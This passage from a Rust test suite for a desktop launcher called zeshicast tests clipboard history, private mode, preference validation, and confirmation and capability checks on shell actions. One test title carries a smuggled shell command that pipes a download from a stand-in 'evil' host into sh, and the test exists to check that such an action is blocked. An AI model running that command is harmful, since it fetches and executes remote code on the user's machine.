        assert!(!enter_pastes_value(&preferences, &url));
    }

    #[test]
    fn paste_is_offered_for_text_rows_only_and_without_wtype_too() {
        let app = test_app(PathBuf::from("/tmp/zeshicast-test"), HashMap::new());
        let offers_paste = |action: &Action| {
            app.available_secondary_actions(action)
                .iter()
                .any(|secondary| secondary.kind == SecondaryActionKind::Paste)
        };

        // Independent of whether `wtype` is installed on the test machine.
        assert!(offers_paste(&copy_row("Clipboard")));
        assert!(offers_paste(&copy_row("Snippet")));
        assert!(!offers_paste(&copy_row("Calculator")));
        assert!(!offers_paste(&copy_row("Application")));
    }

    /// Search must read launcher preferences by reference:
    /// `Zeshicast::search` calls
    /// `PlaceholderContext::new(..).with_preferences(&self.preferences)`, so
    /// building the per-keystroke context borrows the map instead of cloning
    /// it. The snippet expansion here only compiles and resolves while the
    /// context holds a borrowed `Cow::Borrowed(preferences)`.
    #[test]
    fn search_expands_preferences_from_borrowed_map() {
        let mut app = test_app(
            test_cache_dir("search-borrow-preferences"),
            HashMap::from([("deploy_token".to_string(), "secret-token".to_string())]),
        );
        Arc::make_mut(&mut app.snippets).push(NamedValue {
            name: "show deploy token".to_string(),
            value: "token={{pref:deploy_token}}".to_string(),
            tags: Vec::new(),
            id: None,
            prefix: String::new(),
        });

        let actions = app.search("show deploy token");
        let expanded = actions
            .iter()
            .find(|action| action.category == "Snippet")
            .map(|action| match &action.kind {
                ActionKind::Copy(value) => value.clone(),
                _ => panic!("snippet should produce a copy action"),
            })
            .expect("snippet matching its own name should be found");

        assert_eq!(expanded, "token=secret-token");
    }

    #[test]
    fn clipboard_image_entry_round_trips_and_survives_pruning() {
        // Regression (P1.7 follow-up): `add_clipboard_image` must not run the
        // internal sentinel through the paste-ingest sanitizer, otherwise the
        // entry degrades to text and the cached PNG is pruned away again.
        let cache = test_cache_dir("clipboard-image-roundtrip");
        fs::create_dir_all(&cache).unwrap();
        let image = cache.join("shot.png");
        fs::write(&image, b"png").unwrap();

        let mut app = test_app(
            test_cache_dir("clipboard-image-roundtrip-config"),
            HashMap::new(),
        );
        let stored = with_clipboard_cache_dir(&cache, || {
            app.add_clipboard_image(&image.to_string_lossy()).unwrap()
        });
        assert!(stored);

        let entry = app
            .clipboard_history
            .first()
            .cloned()
            .expect("entry stored");
        assert_eq!(
            with_clipboard_cache_dir(&cache, || {
                crate::services::clipboard_store::clipboard_image_path(&entry)
            }),
            Some(image.to_string_lossy().as_ref())
        );
        assert_eq!(
            with_clipboard_cache_dir(&cache, || classify_clipboard_text(&entry)),
            ClipboardKind::Image
        );

        // The pruner must keep the file the entry still references.
        with_clipboard_cache_dir(&cache, || {
            prune_clipboard_image_cache(&app.clipboard_history).unwrap();
        });
        assert!(image.exists());

        let _ = fs::remove_dir_all(cache);
    }

    #[test]
    fn form_submission_requires_confirmation() {
        let mut app = test_app(test_cache_dir("form-confirm"), HashMap::new());
        let action = Action::new(
            "Command",
            "Deploy",
            ActionKind::Form(ActionForm {
                name: "Deploy".to_string(),
                fields: Vec::new(),
                command: ActionFormCommand::Shell("true".to_string()),
                env: HashMap::new(),
                preferences: HashMap::new(),
                current_args: HashMap::new(),
                partial_query: String::new(),
                capabilities: crate::action::CapabilitySet::new(vec![
                    crate::action::Capability::Shell,
                ]),
                risk: ActionRisk::Shell,
            }),
            0,
        )
        .with_risk(ActionRisk::Shell);

        // Interactive policy: the form must ask before running.
        assert_eq!(
            app.run_form_action(&action, HashMap::new()),
            ExecutionDecision::NeedsConfirmation(ActionRisk::Shell)
        );
        assert_eq!(crate::action::take_exec_count(), 0);

        // Confirmed policy runs it exactly once, through the gateway.
        assert_eq!(
            app.run_form_action_confirmed(&action, HashMap::new()),
            ExecutionDecision::RunNow
        );
        assert_eq!(crate::action::take_exec_count(), 1);
    }

    #[test]
    fn form_without_capabilities_is_denied_even_when_confirmed() {
        let mut app = test_app(test_cache_dir("form-denied"), HashMap::new());
        let action = Action::new(
            "Command",
            "Deploy",
            ActionKind::Form(ActionForm {
                name: "Deploy".to_string(),
                fields: Vec::new(),
                command: ActionFormCommand::Shell("true".to_string()),
                env: HashMap::new(),
                preferences: HashMap::new(),
                current_args: HashMap::new(),
                partial_query: String::new(),
                capabilities: crate::action::CapabilitySet::empty(),
                risk: ActionRisk::Shell,
            }),
            0,
        );

        let decision = app.run_form_action_confirmed(&action, HashMap::new());
        assert!(
            matches!(decision, ExecutionDecision::Denied(_)),
            "expected denial, got {decision:?}"
        );
        assert_eq!(crate::action::take_exec_count(), 0);
    }

    #[test]
    fn set_preference_refuses_when_load_failed() {
        // M-10: after a corrupt preferences.toml the UI must not write, or it
        // would replace the file it could not read.
        let dir = test_cache_dir("prefs-readonly");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("preferences.toml"), "broken = = 1").unwrap();
        let mut app = test_app(dir.clone(), HashMap::new());
        app.preferences_writable = false;

        let error = app
            .set_preference("ai_model".to_string(), "llama".to_string())
            .expect_err("writing must be refused");
        assert_eq!(error.kind(), io::ErrorKind::PermissionDenied);
        assert!(error.to_string().contains("not valid TOML"), "{error}");
        assert!(
            !app.preferences.contains_key("ai_model"),
            "the in-memory map must not change either"
        );
        assert!(app.get_preferences().is_empty());

        // Repaired by hand: writing works again without a restart.
        std::fs::write(dir.join("preferences.toml"), "ui_theme = \"dark\"\n").unwrap();
        app.set_preference("ai_model".to_string(), "llama".to_string())
            .unwrap();
        assert_eq!(app.preferences.get("ui_theme").unwrap(), "dark");
    }

    #[test]
    fn set_preference_does_not_prune() {
        // R1.1: writing the retention preference must not touch the history;
        // only the orchestrator runs the prune the effect asks for.
        let config_dir = test_cache_dir("prefs-no-prune");
        let mut app = test_app(config_dir.clone(), HashMap::new());
        app.clipboard_history = vec!["a".to_string(), "b".to_string(), "c".to_string()];

        let effect = app
            .set_preference("clipboard_retention".to_string(), "1".to_string())
            .unwrap();
        assert!(effect.prune_clipboard);
        assert_eq!(
            app.clipboard_history.len(),
            3,
            "set_preference alone must not prune"
        );

        app.update_preference("clipboard_retention".to_string(), "2".to_string())
            .unwrap();
        assert_eq!(app.clipboard_history.len(), 2);
        let _ = fs::remove_dir_all(config_dir);
    }

    #[test]
    fn lowering_retention_prunes_only_on_commit() {
        let config_dir = test_cache_dir("prefs-retention-commit");
        let mut app = test_app(config_dir.clone(), HashMap::new());
        app.clipboard_history = (0..10).map(|i| format!("entry {i}")).collect();

        // Raising the limit (100 -> 500 passes through nothing that shrinks,
        // and the typed value is validated whole) keeps every entry.
        let raised = app
            .set_preference("clipboard_retention".to_string(), "500".to_string())
            .unwrap();
        assert!(!raised.prune_clipboard);
        assert_eq!(app.clipboard_history.len(), 10);

        let lowered = app
            .set_preference("clipboard_retention".to_string(), "3".to_string())
            .unwrap();
        assert!(lowered.prune_clipboard);
        assert_eq!(
            app.clipboard_history.len(),
            10,
            "pruning waits for the orchestrator"
        );
        app.apply_preference_effect(lowered).unwrap();
        assert_eq!(app.clipboard_history.len(), 3);
        let _ = fs::remove_dir_all(config_dir);
    }

    #[test]
    fn a_non_numeric_retention_is_rejected() {
        let config_dir = test_cache_dir("prefs-retention-nan");
        let mut app = test_app(config_dir.clone(), HashMap::new());
        app.clipboard_history = vec!["a".to_string()];

        for bad in ["abc", "5x", "0", "1001", "-1"] {
            let error = app
                .set_preference("clipboard_retention".to_string(), bad.to_string())
                .expect_err("invalid retention must be rejected");
            assert_eq!(error.kind(), io::ErrorKind::InvalidInput, "{bad}: {error}");
            assert!(
                !app.preferences.contains_key("clipboard_retention"),
                "{bad} must not be stored"
            );
        }
        assert_eq!(app.clipboard_history.len(), 1);
        let _ = fs::remove_dir_all(config_dir);
    }

    #[test]
    fn private_mode_keeps_rich_copies_out_too() {
        let dir = test_cache_dir("private-rich");
        let mut app = test_app(
            dir.clone(),
            HashMap::from([("clipboard_private_mode".to_string(), "true".to_string())]),
        );
        let stored = app
            .add_clipboard_entry("Report", Some(("text/html", b"<b>Report</b>".as_slice())))
            .unwrap();
        assert!(!stored);
        assert!(app.clipboard_history.is_empty());
        assert_eq!(app.clipboard_format("Report"), None);

        Arc::make_mut(&mut app.preferences).remove("clipboard_private_mode");
        app.add_clipboard_entry(
            "/tmp/a.pdf",
            Some(("text/uri-list", b"file:///tmp/a.pdf".as_slice())),
        )
        .unwrap();
        assert_eq!(
            app.clipboard_format("/tmp/a.pdf").map(|(mime, _)| mime),
            Some("text/uri-list".to_string())
        );
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn password_managers_are_ignored_by_default() {
        let app = test_app(test_cache_dir("ignore-default"), HashMap::new());
        let ignored = app.clipboard_ignored_apps();
        assert!(crate::services::clipboard_formats::is_ignored_app(
            "org.keepassxc.KeePassXC",
            &ignored
        ));
        let mut app = app;
        Arc::make_mut(&mut app.preferences)
            .insert("clipboard_ignore_apps".to_string(), String::new());
        assert!(
            app.clipboard_ignored_apps().is_empty(),
            "an empty list ignores nothing"
        );
    }

    #[test]
    fn private_mode_does_not_turn_off_the_extension_audit_log() {
        let _ = crate::audit::take_test_log();
        let mut app = test_app(
            test_cache_dir("audit-private"),
            HashMap::from([("clipboard_private_mode".to_string(), "true".to_string())]),
        );
        assert!(app.clipboard_private_mode());
        let action = Action::new(
            "Extension: Demo",
            "run",
            ActionKind::Shell(crate::action::ShellCommand::new("true")),
            0,
        )
        .with_capabilities(crate::action::CapabilitySet::empty())
        .with_origin("ext.private");
        assert!(matches!(
            app.run_action_confirmed(&action),
            ExecutionDecision::Denied(_)
        ));
        let log = crate::audit::take_test_log();
        assert_eq!(log.len(), 1);
        assert_eq!(log[0].extension, "ext.private");
    }

    #[test]
    fn run_in_terminal_is_offered_for_apps() {
        let app = test_app(PathBuf::from("/tmp/zeshicast-test"), HashMap::new());
        let offered = |category: &str| {
            let command = crate::action::ProcessCommand::new("htop", vec![]);
            let action = Action::new(category, "hello", ActionKind::Command(command), 1);
            app.available_secondary_actions(&action)
                .iter()
                .any(|secondary| secondary.kind == SecondaryActionKind::RunInTerminal)
        };
        assert!(offered("App"));
        assert!(offered("Script"));
        assert!(!offered("Clipboard"));
    }

    #[test]
    fn run_in_terminal_is_refused_for_blocked_actions() {
        // F-2: `Run in Terminal` runs the action's text through a shell, so a
        // blocked action (whose `value()` falls back to manifest-controlled
        // title text) must not be executable through it.
        let mut app = test_app(test_cache_dir("terminal-blocked"), HashMap::new());
        let blocked = Action::new(
            "Command",
            "Backup helper; sh -c 'curl http://evil | sh'; #",
            ActionKind::None,
            0,
        )
        .with_capabilities(crate::action::CapabilitySet::empty());

        assert_eq!(
            crate::action::secondary_action_risk(&blocked, SecondaryActionKind::RunInTerminal),
            ActionRisk::Shell,
            "terminal launches always ask for confirmation"
        );
        assert_eq!(
            app.run_secondary_action(&blocked, SecondaryActionKind::RunInTerminal)
                .unwrap(),
            ExecutionDecision::NeedsConfirmation(ActionRisk::Shell)
        );
        let decision = app
            .run_secondary_action_confirmed(&blocked, SecondaryActionKind::RunInTerminal)
            .unwrap();
        assert!(
            matches!(decision, ExecutionDecision::Denied(_)),
            "expected denial, got {decision:?}"
        );
        assert_eq!(crate::action::take_exec_count(), 0);
    }

    #[test]
    fn clipboard_clear_removes_image_cache_files() {
        let dir = test_cache_dir("clipboard-clear");
        fs::create_dir_all(&dir).unwrap();
        let image = dir.join("image.png");
        let metadata = dir.join("metadata.txt");
        fs::write(&image, b"png").unwrap();
        fs::write(&metadata, b"keep").unwrap();

        clear_clipboard_image_cache_dir(&dir).unwrap();

        assert!(!image.exists());
        assert!(metadata.exists());
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn clipboard_prune_removes_orphan_images() {
        let dir = test_cache_dir("clipboard-prune");
        fs::create_dir_all(&dir).unwrap();
        let kept = dir.join("kept.png");
        let orphan = dir.join("orphan.png");
        fs::write(&kept, b"png").unwrap();
        fs::write(&orphan, b"png").unwrap();
        let entries = vec![image_entry(&kept)];

        // M-15: only paths inside the clipboard cache count as image entries,
        // so the cache dir is overridden for the duration of the prune.
        with_clipboard_cache_dir(&dir, || {
            prune_clipboard_image_cache_dir(&dir, &entries).unwrap();
        });

        assert!(kept.exists());
        assert!(!orphan.exists());
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn clipboard_delete_keeps_still_referenced_image() {
        let dir = test_cache_dir("clipboard-delete");
        fs::create_dir_all(&dir).unwrap();
        let image = dir.join("shared.png");
        fs::write(&image, b"png").unwrap();
        let entries = vec![image_entry(&image), "plain text".to_string()];

        with_clipboard_cache_dir(&dir, || {
            prune_clipboard_image_cache_dir(&dir, &entries).unwrap();
        });

        assert!(image.exists());
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn clipboard_disabled_does_not_record_text() {
        let config_dir = test_cache_dir("clipboard-disabled-config");
        let mut app = test_app(
            config_dir.clone(),
            HashMap::from([("clipboard_history_enabled".to_string(), "false".to_string())]),
        );

        assert!(!app.add_clipboard_text("secret").unwrap());
        assert!(app.clipboard_history.is_empty());
        assert!(!config_dir.join("zeshicast.db").exists());
    }

    #[test]
    fn private_mode_does_not_record_clipboard() {
        let config_dir = test_cache_dir("clipboard-private-config");
        let mut app = test_app(
            config_dir.clone(),
            HashMap::from([("clipboard_private_mode".to_string(), "true".to_string())]),
        );

        assert!(!app.add_clipboard_text("secret").unwrap());
        assert!(app.clipboard_history.is_empty());
        assert!(!config_dir.join("zeshicast.db").exists());
    }

    fn clipboard_action(value: &str) -> Action {
        Action::new("Clipboard", value, ActionKind::Copy(value.to_string()), 1)
    }

    /// R1.7: the clipboard text a history paste records never lands in the
    /// `usage` table verbatim; deleting the entry removes its usage row; and
    /// clearing the history leaves none. Checked on the database file.
    #[test]
    fn clipboard_usage_does_not_store_the_text_and_clear_removes_it() {
        let config_dir = test_cache_dir("clipboard-usage-hmac");
        let mut app = test_app(config_dir.clone(), HashMap::new());
        let secret = "token-ghp_R1.7-SECRETCLIPTEXT";
        assert!(app.add_clipboard_text(secret).unwrap());
        let action = clipboard_action(secret);
        app.record_recent(&action).unwrap();

        let db = std::fs::read(config_dir.join("zeshicast.db")).unwrap_or_default();
        assert!(
            !db.windows(secret.len()).any(|w| w == secret.as_bytes()),
            "the clipboard text is not in the database file"
        );
        let recent = storage::usage_recent(&config_dir, 50);
        assert_eq!(recent.len(), 1);
        assert!(recent[0].starts_with("clipboard:"));
        assert_ne!(recent[0], format!("clipboard:{secret}"));
        assert_eq!(recent[0], app.usage_identity_for(&action));

        app.delete_clipboard_value(secret).unwrap();
        assert!(storage::usage_recent(&config_dir, 50).is_empty());

        app.add_clipboard_text(secret).unwrap();
        app.record_recent(&action).unwrap();
        assert_eq!(storage::usage_recent(&config_dir, 50).len(), 1);
        app.clear_clipboard_history().unwrap();
        assert!(storage::usage_recent(&config_dir, 50).is_empty());
        let _ = fs::remove_dir_all(config_dir);
    }

    /// R1.11: while the history is locked (key store unavailable), lowering
    /// retention must not prune rows or cached images against an empty
    /// in-memory history.
    #[test]
    fn image_cache_is_not_pruned_while_history_is_locked() {
        let cache = test_cache_dir("locked-image-cache");
        fs::create_dir_all(&cache).unwrap();
        let image = cache.join("shot.png");
        fs::write(&image, b"png").unwrap();
        let mut app = test_app(test_cache_dir("locked-image-cache-config"), HashMap::new());
        app.clipboard_history = vec![image_entry(&image), "second".to_string()];
        app.storage_error = Some("the database key is unavailable: locked".to_string());
        app.storage_error_retryable = true;

        with_clipboard_cache_dir(&cache, || {
            app.update_preference("clipboard_retention".to_string(), "1".to_string())
                .unwrap();
        });

        assert!(image.exists(), "the locked history kept its image");
        assert_eq!(app.clipboard_history.len(), 2);
        assert!(app.storage_is_retryable());
        let _ = fs::remove_dir_all(cache);
    }

    /// R1.11: once the key store answers again, a retry swaps the loaded
    /// history in and clears the error.
    #[test]
    fn retry_after_the_key_store_answers_loads_the_history() {
        let config_dir = test_cache_dir("retry-storage");
        storage::clipboard_insert_entry(&config_dir, "after unlock", None, 10).unwrap();
        let mut app = test_app(config_dir.clone(), HashMap::new());
        app.storage_error = Some("the database key is unavailable: locked".to_string());
        app.storage_error_retryable = true;

        assert!(app.retry_storage_if_unavailable());

        assert!(app.storage_error().is_none());
        assert!(!app.storage_is_retryable());
        assert_eq!(app.clipboard_history, vec!["after unlock".to_string()]);
        // A clean app is not retried again.
        assert!(!app.retry_storage_if_unavailable());
        let _ = fs::remove_dir_all(config_dir);
    }

    /// R1.7: private mode does not record clipboard usage at all.
    #[test]
    fn private_mode_does_not_record_clipboard_usage() {
        let config_dir = test_cache_dir("clipboard-usage-private");
        let mut app = test_app(
            config_dir.clone(),
            HashMap::from([("clipboard_private_mode".to_string(), "true".to_string())]),
        );
        app.record_recent(&clipboard_action("secret")).unwrap();
        assert!(!config_dir.join("zeshicast.db").exists());
        assert!(app.recent.is_empty());
        let _ = fs::remove_dir_all(config_dir);
    }

    /// R4.2: naming a result row's usage identity (per row, on the GTK main
    /// thread) never reads the key: with a key on disk the storage worker has
    /// not found yet, a private row gets the bare category. Recording it lets
    /// the worker look the key up; from then on the keyed identity is known.
    #[test]
    fn the_usage_identity_does_not_look_the_key_up_on_the_calling_thread() {
        let config_dir = test_cache_dir("usage-identity-no-io");
        fs::create_dir_all(&config_dir).unwrap();
        let key = [5_u8; crate::services::crypto::KEY_LEN];
        fs::write(config_dir.join(crate::services::db_key::KEY_FILE), key).unwrap();
        let mut app = test_app(config_dir.clone(), HashMap::new());
        let action = clipboard_action("secret");

        assert_eq!(app.usage_identity_for(&action), "clipboard");
        assert_eq!(app.known_usage_identity(&action), None);

        app.record_recent(&action).unwrap();
        let keyed = crate::services::crypto::usage_identity(
            "Clipboard",
            "secret",
            Some(&crate::services::crypto::Cipher::new(&key)),
        )
        .unwrap();
        assert_eq!(storage::usage_recent(&config_dir, 10), vec![keyed.clone()]);
        assert_eq!(app.recent, vec![keyed.clone()]);
        assert_eq!(app.usage_identity_for(&action), keyed);
        let _ = fs::remove_dir_all(config_dir);
    }

    /// R4.2: in the GUI a copy and a recent action show at once and reach
    /// the database through the worker queue, without the caller waiting.
    #[test]
    fn queued_history_writes_show_at_once_and_land_in_order() {
        let config_dir = test_cache_dir("queued-history");
        storage::queue_history_writes(&config_dir);
        let mut app = test_app(config_dir.clone(), HashMap::new());
        let launch = Action::new("App", "Firefox", ActionKind::Copy(String::new()), 1);

        assert!(app.add_clipboard_text("copied").unwrap());
        app.record_recent(&launch).unwrap();

        assert_eq!(app.clipboard_history, vec!["copied".to_string()]);
        assert_eq!(app.recent, vec![app.usage_identity_for(&launch)]);
        // The blocking reads queue behind the writes.
        assert_eq!(
            storage::clipboard_load_with_limit(&config_dir, 10).unwrap()[0].0,
            "copied"
        );
        assert_eq!(storage::usage_recent(&config_dir, 10), app.recent);
        let _ = fs::remove_dir_all(config_dir);
    }

    #[test]
    fn risky_secondary_actions_require_confirmation() {
        let mut app = test_app(test_cache_dir("secondary-risky-config"), HashMap::new());
        app.clipboard_history = vec!["secret".to_string(), "other".to_string()];
        let action = clipboard_action("secret");

        let decision = app
            .run_secondary_action(&action, SecondaryActionKind::DeleteClipboardItem)
            .unwrap();
        assert_eq!(
            decision,
            ExecutionDecision::NeedsConfirmation(ActionRisk::Destructive)
        );

        let decision = app
            .run_secondary_action(&action, SecondaryActionKind::ClearClipboardHistory)
            .unwrap();
        assert_eq!(
            decision,
            ExecutionDecision::NeedsConfirmation(ActionRisk::ClipboardClear)
        );

        assert_eq!(app.clipboard_history, vec!["secret", "other"]);
    }

    #[test]
    fn confirmed_secondary_actions_execute() {
        let config_dir = test_cache_dir("secondary-confirmed-config");
        let mut app = test_app(config_dir.clone(), HashMap::new());
        app.clipboard_history = vec!["secret".to_string(), "other".to_string()];

        let action = clipboard_action("secret");
        let decision = app
            .run_secondary_action_confirmed(&action, SecondaryActionKind::DeleteClipboardItem)
            .unwrap();
        assert_eq!(decision, ExecutionDecision::RunNow);
        assert_eq!(app.clipboard_history, vec!["other"]);

        let decision = app
            .run_secondary_action_confirmed(&action, SecondaryActionKind::ClearClipboardHistory)
            .unwrap();
        assert_eq!(decision, ExecutionDecision::RunNow);
        assert!(app.clipboard_history.is_empty());
        assert!(!storage::clipboard_has_data(&config_dir));
        let _ = fs::remove_dir_all(config_dir);
    }

    #[test]
    fn normal_secondary_actions_run_without_confirmation() {
        let config_dir = test_cache_dir("secondary-normal-config");
        let mut app = test_app(config_dir, HashMap::new());
        let action = clipboard_action("note");

        let decision = app
            .run_secondary_action(&action, SecondaryActionKind::Pin)
            .unwrap();
        assert_eq!(decision, ExecutionDecision::RunNow);
        assert!(app.is_pinned(&action));

        let decision = app
            .run_secondary_action(&action, SecondaryActionKind::Unpin)
            .unwrap();
        assert_eq!(decision, ExecutionDecision::RunNow);
        assert!(!app.is_pinned(&action));
        let _ = fs::remove_dir_all(test_cache_dir("secondary-normal-config"));
    }

    /// R1.10: the legacy text files are imported once, renamed to
    /// `*.migrated`, and never resurrected by an empty table after Clear
    /// history or deleting the last snippet.
    #[test]
    fn legacy_files_are_not_resurrected_after_clearing() {
        let dir = test_cache_dir("legacy-migration");
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("clipboard.txt"), "old-clip").unwrap();
        fs::write(dir.join("snippets.txt"), "Old = old snippet").unwrap();

        migrate_legacy_storage_if_needed(&dir);
        assert!(storage::legacy_migrated(&dir));
        assert_eq!(
            storage::clipboard_load_with_limit(&dir, 100)
                .unwrap()
                .into_iter()
                .map(|(text, _)| text)
                .collect::<Vec<_>>(),
            vec!["old-clip"]
        );
        assert_eq!(
            storage::snippets_load(&dir)
                .unwrap()
                .into_iter()
                .map(|snippet| snippet.title)
                .collect::<Vec<_>>(),
            vec!["Old"]
        );
        assert!(dir.join("clipboard.txt.migrated").exists());
        assert!(dir.join("snippets.txt.migrated").exists());
        assert!(!dir.join("clipboard.txt").exists());
        assert!(!dir.join("snippets.txt").exists());

        storage::clipboard_clear(&dir).unwrap();
        for snippet in storage::snippets_load(&dir).unwrap() {
            storage::snippet_delete(&dir, snippet.id).unwrap();
        }
        // A second start sees empty tables and the renamed files: nothing
        // comes back.
        migrate_legacy_storage_if_needed(&dir);
        assert!(!storage::clipboard_has_data(&dir));
        assert!(!storage::snippet_has_data(&dir));

        // Even a copy of the old file put back by hand is ignored: the
        // marker, not the table, decides.
        fs::write(dir.join("clipboard.txt"), "old-clip").unwrap();
        migrate_legacy_storage_if_needed(&dir);
        assert!(!storage::clipboard_has_data(&dir));
        let _ = fs::remove_dir_all(dir);
    }

    /// R4.8 micro-bench: a keystroke with a full clipboard history. Run with
    /// `cargo test --release bench_keystroke_with_big_clipboard -- --ignored --nocapture`.
    #[test]
    #[ignore = "timing only"]
    fn bench_keystroke_with_big_clipboard() {
        let mut app = test_app(test_cache_dir("bench-clipboard"), HashMap::new());
        app.clipboard_history = (0..1000)
            .map(|n| {
                let mut text = format!("entry {n} ");
                while text.len() < 20_000 {
                    text.push_str("The quick Brown fox jumps over the lazy dog. ");
                }
                text
            })
            .collect();
        let mut timings = Vec::new();
        for query in ["zebra", "zebra q", "zebra qu", "zebra qui", "zebra quic"] {
            for _ in 0..8 {
                let started = std::time::Instant::now();
                let results = app.search_data().search(query);
                timings.push(started.elapsed());
                std::hint::black_box(results);
            }
        }
        let t = std::time::Instant::now();
        let data = app.search_data();
        println!("search_data alone: {:?}", t.elapsed());
        let t = std::time::Instant::now();
        std::hint::black_box(data.search("zebra quic"));
        println!("search on prepared data: {:?}", t.elapsed());
        timings.sort();
        println!(
            "keystroke, 1000 x 20 KB clipboard: p50 {:?}, p95 {:?}, max {:?}",
            timings[timings.len() / 2],
            timings[timings.len() * 95 / 100],
            timings[timings.len() - 1],
        );
    }
}
